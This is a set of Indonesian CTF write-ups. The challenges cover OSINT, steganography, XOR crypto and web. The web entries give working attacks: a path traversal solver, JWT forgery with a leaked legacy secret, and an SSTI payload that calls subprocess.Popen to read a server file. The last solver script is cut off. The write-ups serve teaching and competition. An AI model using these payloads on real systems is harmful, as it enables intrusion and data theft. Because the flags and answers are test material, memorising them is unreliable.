24 lowercase hexadecimal SHA-256 characters in the flag.
```

Waktu publikasi `2026-10-12 01:30 WIB` (UTC+7) bila dikonversi ke UTC adalah **`2026-10-11T18:30:00Z`**.

### Langkah 2: Telusuri `UID`, `CONTACT`, `ENTITY`, dan `SLOT` pada `2026-10-11T18:30:00Z`

Kita tampilkan isi `alias-history.csv`, `contact-history.csv`, dan `registry.csv`:

```bash
$ cat alias-history.csv
alias,uid,valid_from_utc,valid_until_utc,source
@pelangi_utara,UID-117,2026-01-01T00:00:00Z,2026-10-11T18:00:00Z,legacy
@pelangi_utara,UID-204,2026-10-11T18:00:00Z,2026-10-11T20:00:00Z,transfer
@pelangi_utara,UID-311,2026-10-11T20:00:00Z,,current
@pelangi_selatan,UID-204,2026-01-01T00:00:00Z,,unrelated

$ cat contact-history.csv
uid,contact_id,valid_from_utc,valid_until_utc,record_id
UID-117,CONTACT-22,2026-01-01T00:00:00Z,,C-OLD
UID-204,CONTACT-41,2026-10-11T17:00:00Z,2026-10-11T19:00:00Z,C-TRANSFER
UID-204,CONTACT-88,2026-10-11T19:00:00Z,,C-NEW
UID-311,CONTACT-55,2026-10-11T20:00:00Z,,C-LATER

$ cat registry.csv
contact_id,entity,slot,valid_from_utc,valid_until_utc,revision
CONTACT-41,ENTITY-PELANGI-07,SLOT-014,2026-10-11T18:00:00Z,2026-10-11T19:00:00Z,approved
CONTACT-41,ENTITY-PELANGI-70,SLOT-041,2026-10-11T19:00:00Z,,superseded
CONTACT-88,ENTITY-PELANGI-08,SLOT-088,2026-10-11T19:00:00Z,,current
CONTACT-22,ENTITY-PELANGI-02,SLOT-002,2026-01-01T00:00:00Z,,legacy
CONTACT-55,ENTITY-PELANGI-55,SLOT-055,2026-10-11T20:00:00Z,,current
```

Dari ketiga tabel di atas pada waktu **`2026-10-11T18:30:00Z`**:
1. **`alias-history.csv`**: `@pelangi_utara` dimiliki oleh **`UID-204`** (`2026-10-11T18:00:00Z <= 18:30:00Z < 2026-10-11T20:00:00Z`).
2. **`contact-history.csv`**: `UID-204` terhubung ke **`CONTACT-41`** (`2026-10-11T17:00:00Z <= 18:30:00Z < 2026-10-11T19:00:00Z`).
3. **`registry.csv`**: `CONTACT-41` terdaftar pada **`ENTITY-PELANGI-07`** dan **`SLOT-014`** (`2026-10-11T18:00:00Z <= 18:30:00Z < 2026-10-11T19:00:00Z`).

Maka jawaban kanonisnya adalah:
```text
UID-204|ENTITY-PELANGI-07|SLOT-014
```

### Langkah 3: Hitung Hash SHA-256 Flag

Kita hitung SHA-256 dari string `UID-204|ENTITY-PELANGI-07|SLOT-014` tanpa newline:

```bash
$ printf "UID-204|ENTITY-PELANGI-07|SLOT-014" | sha256sum
74c32387760628b6ec0dcdfc25bf0dc0ea94879a82b5916e0ef2169d40f08b90  -
```

## Flag

```text
CF2{kampung_pelangi_74c32387760628b6ec0dcdfc}
```

---

---
title: "Kota Lama"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: forensics
difficulty: medium
points: 100
flag_format: "CF2{kota_lama_...}"
author: "Tim CF26-FDD02A8E7756"
---

# Kota Lama

## Ringkasan

Tiga berkas gambar diambil dari satu arsip. Rantai penguasaan (`chain-of-custody.csv`) menunjukkan mana yang benar-benar salinan kamera asli; dua berkas lainnya adalah turunan atau scan independen yang membawa pesan LSB pengecoh.

## Solusi

### Langkah 1: Ikuti rantai penguasaan

`chain-of-custody.csv` mencatat tiga operasi: `camera_ingest` menghasilkan **capture-101.png** (hash input kosong karena ia sumbernya sendiri -- ini yang asli), `resize_and_reencode` menghasilkan **capture-102.png** dengan `input_sha256` yang cocok dengan hash capture-101 (jadi ia turunan sah, bukan asli), dan `independent_scan` menghasilkan **capture-103.png** tanpa `input_sha256` sama sekali (bukan turunan dari capture-101 -- scan terpisah, kemungkinan pengecoh).

### Langkah 2: Ekstraksi LSB hanya pada capture-101.png

Baca bit paling rendah tiap kanal R, G, B berurutan kiri ke kanan, atas ke bawah, MSB per byte lebih dahulu, berhenti pada byte NUL pertama. capture-101 menghasilkan `KL-ORIGINAL-7F2A`, sedangkan capture-102 dan capture-103 masing-masing menghasilkan `KL-PREVIEW-DECOY` dan `KL-SCAN-NO-RECORD` -- mengonfirmasi keduanya adalah pengecoh.

Jalankan dari folder `writeup/` (lampiran ada di `attachments/`):

```bash
python3 -I solve-kota-lama.py
```

Skrip lengkap:

```python
"""Solver untuk Kota Lama (Digital Forensics, CF2026). Membutuhkan exiftool
untuk membandingkan metadata (tanda tangan rantai penguasaan) dan Pillow
untuk membaca piksel PNG."""
import hashlib
import io
import os
import subprocess
import sys
import tempfile
import zipfile

from PIL import Image

ZIP = sys.argv[1] if len(sys.argv) > 1 else "attachments/kota-lama-lampiran.zip"


def lsb_message(png_bytes):
    """Baca bit paling rendah kanal R,G,B berurutan kiri->kanan, atas->bawah,
    MSB per byte lebih dahulu. Berhenti pada byte NUL pertama."""
    im = Image.open(io.BytesIO(png_bytes)).convert("RGB")
    w, h = im.size
    px = im.load()
    bits = [c & 1 for y in range(h) for x in range(w) for c in px[x, y]]
    out = bytearray()
    for i in range(0, len(bits) - 7, 8):
        b = 0
        for j in range(8):
            b = (b << 1) | bits[i + j]
        if b == 0:
            break
        out.append(b)
    return bytes(out)


with zipfile.ZipFile(ZIP) as z:
    custody = z.read("chain-of-custody.csv").decode("utf-8")
    captures = {
        name: z.read(name)
        for name in z.namelist()
        if name.startswith("capture-") and name.endswith(".png")
    }

# 1. Rantai penguasaan: capture-101 adalah ingest kamera asli. capture-102 adalah
#    preview hasil resize+reencode dengan input_sha256 yang cocok dengan hash
#    capture-101 -- turunan sah. capture-103 (independent_scan) tidak punya
#    input_sha256 -- bukan turunan dari capture-101, jadi bukan salinan asli.
print("--- chain-of-custody.csv ---")
print(custody)

with tempfile.TemporaryDirectory() as tmp:
    for name, data in captures.items():
        path = os.path.join(tmp, name)
        with open(path, "wb") as fh:
            fh.write(data)
        h = hashlib.sha256(data).hexdigest()
        print(name, "sha256:", h)

original_hash = hashlib.sha256(captures["capture-101.png"]).hexdigest()
assert f"camera_ingest,{original_hash}," in custody.replace(" ", "")
print("capture-101.png dikonfirmasi sebagai ORIGINAL (camera_ingest).")

# 2. Ekstraksi LSB dari berkas asli saja.
pesan = lsb_message(captures["capture-101.png"])
print("pesan (capture-101, asli):", pesan)
print("pesan (capture-102, turunan/decoy):", lsb_message(captures["capture-102.png"]))
print("pesan (capture-103, scan independen/decoy):", lsb_message(captures["capture-103.png"]))

flag = "CF2{kota_lama_" + hashlib.sha256(pesan).hexdigest()[:24] + "}"
print("flag:", flag)
```

Hasil:

```
capture-101.png dikonfirmasi sebagai ORIGINAL (camera_ingest).
pesan (capture-101, asli): b'KL-ORIGINAL-7F2A'
pesan (capture-102, turunan/decoy): b'KL-PREVIEW-DECOY'
pesan (capture-103, scan independen/decoy): b'KL-SCAN-NO-RECORD'
flag: CF2{kota_lama_0b4f827d6420e7b43df1fa64}
```

## Flag

```
CF2{kota_lama_0b4f827d6420e7b43df1fa64}
```

---

---
title: "Kucingan"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: osint
difficulty: easy
points: 125
flag_format: "CF2{osint_kucingan_<24 karakter pertama SHA256(teks tersebut)>}"
author: "Tim CF26-FDD02A8E7756"
---

# Kucingan

## Ringkasan

Dari metadata EXIF pada `gerobak.jpg`, foto diambil pada **`2026-10-12`** (`Modify Date: 2026:10:12 00:05:00` WIB) di koordinat **`(-6.9675, 110.4169444)`**. Pada `gerai.csv`, gerai `K040` yang berada persis di titik tersebut sudah tidak aktif (`until_date_exclusive = 2026-10-11`). Gerai aktif (`2026-10-01 <= 2026-10-12 < 2026-11-01`) dengan jarak terdekat dari titik foto adalah **`K011`** (`-6.9674600, 110.4169844`, selisih hanya `0.00004` derajat atau ~6,2 meter) dengan operator **`A11`**. String `K011|A11|2026-10-12` menghasilkan 24 karakter pertama SHA-256 `304acad5fac477f4232a955e`.

## Solusi

### Langkah 1: Baca `kebijakan.txt` dan Ekstrak EXIF `gerobak.jpg`

Kita periksa aturan di `kebijakan.txt` dan baca tanggal serta koordinat GPS desimal pada `gerobak.jpg` menggunakan `exiftool`:

```bash
$ cat kebijakan.txt
Koordinat gerai berupa WGS84. Pilih gerai aktif pada tanggal foto, lalu jarak geodesik terdekat. Interval tanggal [from_date, until_date_exclusive). Operator dapat berganti. Semua lokasi dan operator merupakan simulasi.

$ exiftool -n -ModifyDate -GPSLatitude -GPSLongitude gerobak.jpg
Modify Date                     : 2026:10:12 00:05:00
GPS Latitude                    : -6.9675
GPS Longitude                   : 110.416944444444
```

Dari metadata EXIF diperoleh:
- Tanggal foto (WIB): **`2026-10-12`**
- Koordinat foto: **`(-6.9675000, 110.4169444)`**

### Langkah 2: Cari Gerai Aktif Terdekat di `gerai.csv`

Kita filter baris pada `gerai.csv` yang berada di sekitar lintang `-6.967`:

```bash
$ grep ",-6\.967" gerai.csv
K011,-6.9674600,110.4169844,2026-10-01,2026-11-01,A11
K025,-6.9670000,110.4160000,2026-10-05,2026-10-11,A25
K027,-6.9673500,110.4170944,2026-10-01,2026-11-01,A27
K028,-6.9677000,110.4166000,2026-09-28,2026-10-25,A28
K040,-6.9675000,110.4169444,2026-10-01,2026-10-11,A40
```

Kita periksa masa berlaku `[from_date, until_date_exclusive)` pada tanggal **`2026-10-12`** dan jaraknya ke `(-6.9675000, 110.4169444)`:
- `K040` (`-6.9675000, 110.4169444`): **Tidak aktif** karena `until_date_exclusive` adalah `2026-10-11`.
- `K025` (`-6.9670000, 110.4160000`): **Tidak aktif** karena `until_date_exclusive` adalah `2026-10-11`.
- **`K011`** (`-6.9674600, 110.4169844`): **Aktif** (`2026-10-01` s/d `2026-11-01`), operator **`A11`**, dengan selisih koordinat paling dekat ($\Delta\text{lat} = 0.00004^\circ$, $\Delta\text{lon} = 0.00004^\circ \approx 6{,}2\text{ m}$).
- `K027` (`-6.9673500, 110.4170944`): Aktif, namun lebih jauh ($\Delta\text{lat} = 0.00015^\circ$, $\Delta\text{lon} = 0.00015^\circ \approx 23{,}5\text{ m}$).
- `K028` (`-6.9677000, 110.4166000`): Aktif, namun lebih jauh ($\Delta\text{lat} = -0.00020^\circ$, $\Delta\text{lon} = -0.00034^\circ \approx 44{,}2\text{ m}$).

Dengan demikian, jawaban kanonis dengan format `ID_GERAI|OPERATOR|YYYY-MM-DD` adalah:
```text
K011|A11|2026-10-12
```

### Langkah 3: Hitung Hash SHA-256 Flag

Kita hitung SHA-256 dari string `K011|A11|2026-10-12` tanpa newline:

```bash
$ printf "K011|A11|2026-10-12" | sha256sum
304acad5fac477f4232a955ee61031e193132e3547314ef51f71e6cb74100851  -
```

## Flag

```text
CF2{osint_kucingan_304acad5fac477f4232a955e}
```

---

---
title: "Lawang Sewu"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: web
difficulty: easy
points: 100
flag_format: "CF2{web_lawang_sewu_...} (dikembalikan langsung oleh layanan)"
author: "Tim CF26-FDD02A8E7756"
---

# Lawang Sewu

## Deskripsi Soal

> Portal arsip menampilkan dokumen lewat parameter `page`. Periksa bagaimana aplikasi memuat berkas konfigurasi dan temukan dokumen bukti yang tersimpan di direktori non-publik.
>
> Akses soal: `http://103.196.155.224:8101`  
> Format jawaban: flag lengkap `CF2{...}`. Target pengujian hanya layanan soal ini.

---

## Ringkasan Alur Penyelesaian

1. **Inspeksi Tautan & Path Traversal Satu Level (`/arsip?page=../config.ini`):** Halaman utama portal arsip memuat daftar dokumen publik (`/arsip?page=sejarah.txt`, dll.) serta tautan menuju `/arsip?page=../config.ini`. Pengujian menunjukkan bahwa server memblokir traversal bertingkat (`../../`), namun mengizinkan traversal satu level (`../`) keluar dari folder `public/`.
2. **Pembacaan Berkas Privat (`/arsip?page=../private/receipt.txt`):** Isi berkas `config.ini` mengungkap bahwa dokumen internal bernama `receipt.txt` disimpan pada direktori sejajar bernama `private`. Dengan mengakses `page=../private/receipt.txt` (tetap menggunakan satu level `../`), server mengembalikan flag secara langsung.

---

## Pembahasan Langkah demi Langkah

### Langkah 1: Membaca `config.ini` via Traversal Satu Level

Saat membuka `http://103.196.155.224:8101`, halaman menampilkan tautan pembacaan dokumen melalui endpoint `/arsip?page=`. Salah satu tautan yang tersedia di halaman utama mengarah ke `page=../config.ini`.

Ketika kami mencoba melakukan path traversal lebih dalam seperti `page=../../etc/passwd`, server menolak request tersebut karena membatasi jumlah segmen `..`. Namun, karena `../config.ini` hanya naik satu level dari direktori dokumen publik (`public/`), request tersebut diizinkan dan menampilkan konfigurasi internal aplikasi:

```ini
[arsip]
direktori_publik = public
direktori_pribadi = private
berkas_bukti = receipt.txt
```

### Langkah 2: Mengakses `../private/receipt.txt`

Dari `config.ini`, kita mengetahui struktur direktori di sisi server:
- Dokumen reguler dibaca dari `public/<page>`
- Direktori `private/` berada sejajar (sibling) dengan `public/`
- Berkas target bernama `receipt.txt` di dalam `private/`

Karena berpindah dari `public/` ke `private/receipt.txt` hanya membutuhkan satu kali naik direktori (`../private/receipt.txt`), filter anti-traversal tidak memblokir request tersebut.

![Langkah 1 & 2 - Pembacaan config.ini dan Ekstraksi Flag Lawang Sewu](screenshots/lawang_sewu_step1_terminal_solver.png)

---

## Skrip Solver Otomatis (`solve-lawang-sewu.py`)

```bash
python3 -I solve-lawang-sewu.py
```

```python
"""Solver untuk Lawang Sewu (Web Security, CF2026).
Target: http://103.196.155.224:8101 (layanan soal resmi; satu-satunya target yang sah).
Hanya memakai pustaka standar."""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://103.196.155.224:8101"


def get(page):
    q = urllib.parse.urlencode({"page": page})
    return urllib.request.urlopen(f"{BASE}/arsip?{q}", timeout=10).read().decode()


# 1. Path traversal: halaman utama sudah menyebutkan "../config.ini" sebagai
#    dokumen "Konfigurasi arsip" -- satu level traversal diterima, dua level
#    ("../../...") ditolak server.
config = get("../config.ini")
print("--- config.ini ---")
print(config)

# 2. config.ini membocorkan nama berkas internal (receipt.txt) di direktori
#    "private" yang sejajar dengan direktori publik tempat page=sejarah.txt dkk
#    berada. Lintasi satu level yang sama ke direktori private tersebut.
flag = get("../private/receipt.txt").strip()
print("flag:", flag)
```

Output eksekusi:

```text
--- config.ini ---
[arsip]
direktori_pribadi = private
...
flag: CF2{web_lawang_sewu_e4710b37cd0f26958ead}
```

---

## Flag

```text
CF2{web_lawang_sewu_e4710b37cd0f26958ead}
```

---

---
title: "Lumpia"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: cryptography
difficulty: easy
points: 250
flag_format: "CF2{crypto_lumpia_...}"
author: "Tim CF26-FDD02A8E7756"
---

# Lumpia

## Ringkasan

Setiap rekaman transaksi pada `transactions.json` dienkripsi menggunakan operasi XOR berulang dengan mask tetap sepanjang 16 byte dan offset yang selalu direset ke nol pada awal tiap transaksi (`release-note.txt`). Karena 16 byte pertama plaintext transaksi `L-001` bocor melalui potongan spool printer (`LUMPIA-ORDER-V3:` pada `spool-recovery.json`), kita dapat langsung meng-XOR 16 byte pertama ciphertext `L-001` dengan string `LUMPIA-ORDER-V3:` untuk mendapatkan mask 16 byte secara utuh, lalu menggunakannya untuk mendekripsi muatan transaksi `L-002`.

## Solusi

### Langkah 1: Baca Catatan Implementasi & Data Transaksi

Kita periksa isi ketiga berkas yang ada di dalam arsip lampiran (`release-note.txt`, `spool-recovery.json`, dan `transactions.json`):

```bash
$ cat release-note.txt
Legacy wire format: XOR per-byte, secret 16-byte repeated mask, offset direset setiap record. Tidak ada salt per transaksi. Catatan ini menjelaskan implementasi, bukan nilai secret.

$ cat spool-recovery.json
{
  "message_id": "L-001",
  "plaintext_prefix": "LUMPIA-ORDER-V3:",
  "source": "printer spool recover; prefix exactly 16 ASCII bytes"
}

$ cat transactions.json
[
  {
    "id": "L-001",
    "ciphertext_hex": "cad02fd0dbd2517592c115d1a37498fbb6b552b8a6a2474aaff724eae14c96f2bdf103e2fef6410af7"
  },
  {
    "id": "L-002",
    "ciphertext_hex": "c5c350fbf1e1054ab4ea0feffb4fdba8e7da52e6f0a04908f8e766bbeb4498a0b7e601b5aaaa01"
  },
  {
    "id": "L-003",
    "ciphertext_hex": "cad02fd0dbd2517592c115d1a37498fbb6b552b8a6a1474aaff724eae14c96f0bdf103e2fef6410bf1"
  }
]
```

Dari ketiga berkas tersebut terlihat jelas:
- Panjang mask XOR adalah **16 byte** dan diulang dari indeks `0` untuk setiap transaksi tanpa salt (terbukti dari 16 byte pertama `L-001` dan `L-003` yang sama-sama bernilai `cad02fd0dbd2517592c115d1a37498fb`).
- 16 byte pertama plaintext `L-001` adalah `LUMPIA-ORDER-V3:` (tepat 16 karakter ASCII).

### Langkah 2: Pulihkan Mask 16-Byte & Dekripsi `L-002`

Karena $\text{Ciphertext}_{L\text{-}001}[0..15] = \text{Plaintext}_{L\text{-}001}[0..15] \oplus \text{Mask}[0..15]$, maka seluruh 16 byte `Mask` diperoleh langsung dengan meng-XOR 16 byte pertama ciphertext `L-001` (`cad02fd0dbd2517592c115d1a37498fb`) dengan `LUMPIA-ORDER-V3:`:

```bash
$ printf "LUMPIA-ORDER-V3:" | xxd -p
4c554d5049412d4f524445522d56333a
```

Kita hitung nilai `Mask` 16-byte tersebut lalu gunakan untuk mendekripsi `L-002`:

```bash
$ python3 -c "
c1 = bytes.fromhex('cad02fd0dbd2517592c115d1a37498fb')
p1 = b'LUMPIA-ORDER-V3:'
mask = bytes(a ^ b for a, b in zip(c1, p1))
print('Mask (16B):', mask.hex())

c2 = bytes.fromhex('c5c350fbf1e1054ab4ea0feffb4fdba8e7da52e6f0a04908f8e766bbeb4498a0b7e601b5aaaa01')
print('L-002     :', bytes(c ^ mask[i % 16] for i, c in enumerate(c2)).decode())
"
Mask (16B): 8685628092937c3ac08550838e22abc1
L-002     : CF2{crypto_lumpia_0fb3528b68ef3a1cc589}
```

## Flag

```text
CF2{crypto_lumpia_0fb3528b68ef3a1cc589}
```

---

---
title: "Pantai Marina"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: osint
difficulty: easy
points: 150
flag_format: "CF2{osint_pantai_marina_<24 karakter pertama SHA256(teks tersebut)>}"
author: "Tim CF26-FDD02A8E7756"
---

# Pantai Marina

## Ringkasan

Dari `post.txt` dan `rules.txt`, penumpang `@dimas_senja` memiliki ID pelanggan **`PX-883`** dan naik kapal terakhir yang benar-benar berlayar (**`SAILED`**) pada `2026-10-12` sebelum laporan ditutup pukul `18:00 WIB`. Pada `trip-status.csv`, perjalanan terakhir pada `2026-10-12` yang berstatus `SAILED` adalah **`TR-702`** (`17:15 WIB`; sedangkan `TR-701` pukul `17:30` berstatus `CANCELLED` dan `TR-703` pukul `17:45` hanya `SCHEDULED`). Dari `manifest-versions.csv`, revisi terakhir untuk `TR-702` dan `PX-883` sebelum pukul `18:00 WIB` adalah tiket **`0926`** dengan status **`boarded`**. String `TR-702|0926|boarded` menghasilkan 24 karakter pertama SHA-256 `1e6a2bc634e8564f0b4f4549`.

## Solusi

### Langkah 1: Baca `post.txt` dan `rules.txt`

Kita periksa informasi akun pelanggan di `post.txt` dan ketentuan status pelayaran serta manifes di `rules.txt`:

```bash
$ cat post.txt
@dimas_senja: pulang dengan kapal terakhir yang jadi berlayar, 12 Oktober 2026. Receipt akun pelanggan PX-883.

$ cat rules.txt
Status SAILED berarti benar-benar berlayar; SCHEDULED belum menjadi bukti berlayar. Manifes append-only: untuk tiap trip+passenger, gunakan versi terakhir pada/before waktu penutupan laporan. State booked belum membuktikan boarded. Semua waktu berzona WIB.
```

Dari sini diketahui ID penumpang adalah **`PX-883`** dan batas waktu penutupan laporan adalah **`2026-10-12T18:00:00+07:00`**.

### Langkah 2: Cari Kapal Terakhir yang Berstatus `SAILED` pada `2026-10-12`

Kita urutkan jadwal keberangkatan tanggal `2026-10-12` pada `trip-status.csv` dan lihat jadwal paling sore:

```bash
$ grep ",2026-10-12," trip-status.csv | sort -t, -k3 | tail -n 8
TR-118,2026-10-12,16:00,SAILED,2026-10-10T00:00:00+07:00
TR-128,2026-10-12,16:00,SAILED,2026-10-10T00:00:00+07:00
TR-138,2026-10-12,16:00,SAILED,2026-10-10T00:00:00+07:00
TR-148,2026-10-12,16:00,SAILED,2026-10-10T00:00:00+07:00
TR-158,2026-10-12,16:00,SAILED,2026-10-10T00:00:00+07:00
TR-702,2026-10-12,17:15,SAILED,2026-10-12T17:20:00+07:00
TR-701,2026-10-12,17:30,CANCELLED,2026-10-12T17:10:00+07:00
TR-703,2026-10-12,17:45,SCHEDULED,2026-10-12T17:00:00+07:00
```

Sesuai `rules.txt`:
- `TR-703` (`17:45`) berstatus `SCHEDULED` (belum menjadi bukti berlayar).
- `TR-701` (`17:30`) berstatus `CANCELLED` (dibatalkan).
- **`TR-702`** (`17:15`) berstatus **`SAILED`** (diperbarui pada `17:20:00+07:00`, sebelum penutupan laporan `18:00:00+07:00`).

Maka perjalanan yang dimaksud adalah **`TRIP = TR-702`**.

### Langkah 3: Cek Manifes Terakhir untuk `TR-702` dan `PX-883`

Kita filter `manifest-versions.csv` untuk perjalanan `TR-702` dan penumpang `PX-883`:

```bash
$ grep "^TR-702,PX-883" manifest-versions.csv
TR-702,PX-883,0926,2026-10-12T17:18:00+07:00,boarded
TR-702,PX-883,0915,2026-10-12T16:00:00+07:00,booked
```

Versi terakhir sebelum pukul `18:00:00+07:00` adalah versi pukul `17:18:00+07:00` dengan nomor tiket **`0926`** dan status **`boarded`**.

Maka jawaban kanonis dengan format `TRIP|TICKET|STATE` adalah:
```text
TR-702|0926|boarded
```

### Langkah 4: Hitung Hash SHA-256 Flag

Kita hitung SHA-256 dari string `TR-702|0926|boarded` tanpa newline:

```bash
$ printf "TR-702|0926|boarded" | sha256sum
1e6a2bc634e8564f0b4f4549d2a20ef73a8b8c0284086f16d476c019800a803b  -
```

## Flag

```text
CF2{osint_pantai_marina_1e6a2bc634e8564f0b4f4549}
```

---

---
title: "Pasar Johar"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: web
difficulty: hard
points: 500
flag_format: "CF2{web_pasar_johar_...} (dikembalikan langsung oleh layanan)"
author: "Tim CF26-FDD02A8E7756"
---

# Pasar Johar

## Deskripsi Soal

> Sebuah akun pembeli mampu membuka fungsi pedagang dan mengekspor laporan internal. Temukan rangkaian kelemahan yang memungkinkan kejadian itu.
>
> Akses soal: `http://103.196.155.224:8103`  
> Format jawaban: flag lengkap `CF2{...}`. Target pengujian hanya layanan soal ini.

---

## Ringkasan Alur Penyelesaian

1. **Reconnaissance & Kebocoran Source Map (`/static/app.js.map`):** Saat memeriksa aset statis di halaman `/login`, file `/static/app.js` memuat referensi sourcemap `/static/app.js.map`. Di dalam field `sourcesContent`, tersimpan file `src/config/legacy.js` yang membocorkan konfigurasi kunci HMAC JWT masa transisi (`kid: johar-legacy-01` beserta nilai `secret`-nya) yang masih diterima oleh verifikator backend.
2. **Eskalasi Peran via JWT `kid` Key Selection (`buyer` -> `merchant`):** Login menggunakan kredensial demo pembeli (`pembeli01` / `johar-demo`) menghasilkan JWT dengan header `kid: johar-current-01` dan klaim `"role": "buyer"`. Karena secret `johar-current-01` tidak diketahui namun backend menerima seluruh `kid` yang terdaftar di keyring internal, kami menempa token baru dengan `"role": "merchant"` dan mengubah header menjadi `"kid": "johar-legacy-01"`, lalu menandatanganinya menggunakan secret legacy yang bocor.
3. **Server-Side Template Injection (SSTI) pada `/merchant/preview`:** Dasbor `/merchant` menampilkan informasi lokasi berkas laporan kas internal (`/srv/johar/internal/laporan-final.txt`) serta fitur pratinjau template di `/merchant/preview?template=`. Parameter `template` mengevaluasi ekspresi Python di dalam blok `{{ ... }}`. Dengan menelusuri hierarki objek Python (`''.__class__.__mro__[1].__subclasses__()`) dan memfilter class `Popen` berdasarkan nama, kami membaca isi `/srv/johar/internal/laporan-final.txt` untuk mendapatkan flag.

---

## Pembahasan Langkah demi Langkah

### Langkah 1: Enumerasi Awal & Menemukan Kebocoran di `/static/app.js.map`

Saat pertama kali membuka layanan di `http://103.196.155.224:8103/login`, halaman menampilkan form login beserta catatan kredensial akun demo pembeli (`pembeli01` / `johar-demo`). Sebelum mencoba login, kami memeriksa source HTML dan tab Network pada Developer Tools untuk melihat aset statis yang dimuat oleh halaman.

Halaman memanggil skrip `/static/app.js`. Ketika isi `/static/app.js` diperiksa, bagian akhir file mencantumkan direktif sourcemap `//# sourceMappingURL=/static/app.js.map`.

```bash
curl -s http://103.196.155.224:8103/static/app.js.map | jq .
```

Ketika `/static/app.js.map` diunduh dan dibaca, objek JSON tersebut menyimpan array `sourcesContent` dari kode sumber asli sebelum di-bundle. Pada indeks ke-1 (`src/config/legacy.js`), terdapat komentar pengembang dan konstanta kunci JWT lama:

```javascript
// Konfigurasi lama masa transisi (masih diterima verifikator JWT)
export const legacyJwt = {
  kid: johar-legacy-01
  secret: b7fb9c7257c3940afd60a8e28eaa9f2906a357571571443803977257b7acb2dd
};
```

![Langkah 1 - Inspeksi Login dan Kebocoran Source Map](screenshots/johar_step1_browser_sourcemap.png)

Dari temuan ini kita mengantongi dua informasi penting:
- Key ID lama: `johar-legacy-01`
- HMAC Secret: `b7fb9c7257c3940afd60a8e28eaa9f2906a357571571443803977257b7acb2dd`

---

### Langkah 2: Login Akun Pembeli & Eskalasi Privilege via JWT `kid`

Selanjutnya kami melakukan login ke `/login` menggunakan akun demo `pembeli01` dan password `johar-demo`:

```bash
curl -s -X POST http://103.196.155.224:8103/login \
  -d "username=pembeli01&password=johar-demo"
```

Server mengembalikan token JWT di dalam elemen `<pre>`. Setelah bagian header dan payload di-decode dari Base64URL, strukturnya terlihat seperti berikut:

- **Header:** `{"alg":"HS256","kid":"johar-current-01","typ":"JWT"}`
- **Payload:** `{"sub":"pembeli01","role":"buyer"}`

Apabila token pembeli ini langsung dipakai untuk mengakses `/merchant` dengan header `Authorization: Bearer <token>`, server menolak akses dengan `HTTP 403 Forbidden` karena endpoint tersebut mewajibkan klaim `role` bernilai `merchant`.

Karena kita tidak mengetahui secret untuk `johar-current-01`, kita tidak bisa langsung memodifikasi payload pada `kid` tersebut. Namun, sesuai catatan di `legacy.js`, verifikator JWT di sisi server masih mendukung multi-key lookup berdasarkan nilai `kid` pada header token. Dengan demikian, kita dapat:
1. Mengubah `kid` di header menjadi `johar-legacy-01`.
2. Mengubah `role` di payload menjadi `merchant`.
3. Menandatangani ulang token (`HMAC-SHA256`) menggunakan secret `b7fb9c7257c3940afd60a8e28eaa9f2906a357571571443803977257b7acb2dd`.

![Langkah 2 - Dekode Token Pembeli dan Penempaan JWT Merchant](screenshots/johar_step2_terminal_jwt_forge.png)

Saat token hasil tempaan dikirimkan ke `GET /merchant`, server menerima tanda tangan tersebut dan membuka halaman **Dasbor Pedagang Pasar Johar**. Halaman dasbor ini mengungkap dua petunjuk krusial berikutnya:
1. Fitur pratinjau template pedagang pada endpoint `/merchant/preview?template=...`
2. Catatan lokasi penyimpanan laporan di server: `/srv/johar/internal/laporan-final.txt`

---

### Langkah 3: Eksploitasi SSTI pada `/merchant/preview` untuk Membaca Laporan Internal

Tahap berikutnya adalah menguji bagaimana parameter `template` pada `/merchant/preview` diproses oleh backend.

Saat kami mengirimkan input uji `{{ 7*7 }}`, server mengembalikan hasil evaluasi `49`. Namun, ketika kami mencoba tag statement Jinja2 standar seperti `{% print(7*7) %}` atau objek konteks implisit seperti `{{ self }}` / `{{ config }}`, evaluasi gagal. Hal ini menunjukkan bahwa backend menggunakan custom template evaluator yang mengeksekusi isi di dalam `{{ ... }}` sebagai ekspresi Python (`eval`), tanpa variabel global builtin langsung tetapi mengizinkan akses atribut dunder (`__class__`, `__mro__`, `__subclasses__`) pada objek literal Python.

Untuk mengeksekusi perintah pembacaan berkas `/srv/johar/internal/laporan-final.txt`, kita dapat naik dari objek string literal `''` ke base class `object` (`''.__class__.__mro__[1]`), lalu mengambil daftar seluruh subclass yang dimuat di memori via `__subclasses__()`.

Satu detail teknis yang kami temukan saat pengujian manual: urutan elemen di dalam `__subclasses__()` berubah-ubah antar-request (karena aplikasi dijalankan di balik multi-worker sehingga urutan import modul di tiap worker tidak identik). Jika kita memakai indeks statis seperti `__subclasses__()[245]`, exploit sering meleset ke class lain. Solusi paling bersih dan deterministik adalah memfilter class `subprocess.Popen` langsung menggunakan list comprehension di dalam satu ekspresi:

```python
{{ [c for c in ''.__class__.__mro__[1].__subclasses__() if c.__name__=='Popen'][0](['cat','/srv/johar/internal/laporan-final.txt'],stdout=-1).communicate() }}
```

![Langkah 3 - Eksploitasi SSTI pada Endpoint Pratinjau Merchant](screenshots/johar_step3_browser_merchant_ssti.png)

Begitu request dikirim dengan header `Authorization: Bearer <forged_jwt>`, `Popen` menjalankan `cat /srv/johar/internal/laporan-final.txt` dan mengembalikan tuple `(stdout, stderr)` yang berisi flag:

```text
(b'CF2{web_pasar_johar_4013c0f749b871c9635a}\n', b'')
```

---

## Skrip Solver Otomatis (`solve-pasar-johar.py`)

Seluruh rangkaian eksploitasi di atas dapat direproduksi secara otomatis dari awal hingga mendapatkan flag menggunakan pustaka standar Python:

```bash
python3 -I solve-pasar-johar.py
```

```python
"""Solver untuk Pasar Johar (Web Security, CF2026).
Target: http://103.196.155.224:8103 (layanan soal resmi; satu-satunya target yang sah).
Hanya memakai pustaka standar."""
import base64
import hashlib
import hmac
import json
import re
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://103.196.155.224:8103"


def get(path, headers=None):
    req = urllib.request.Request(BASE + path, headers=headers or {})
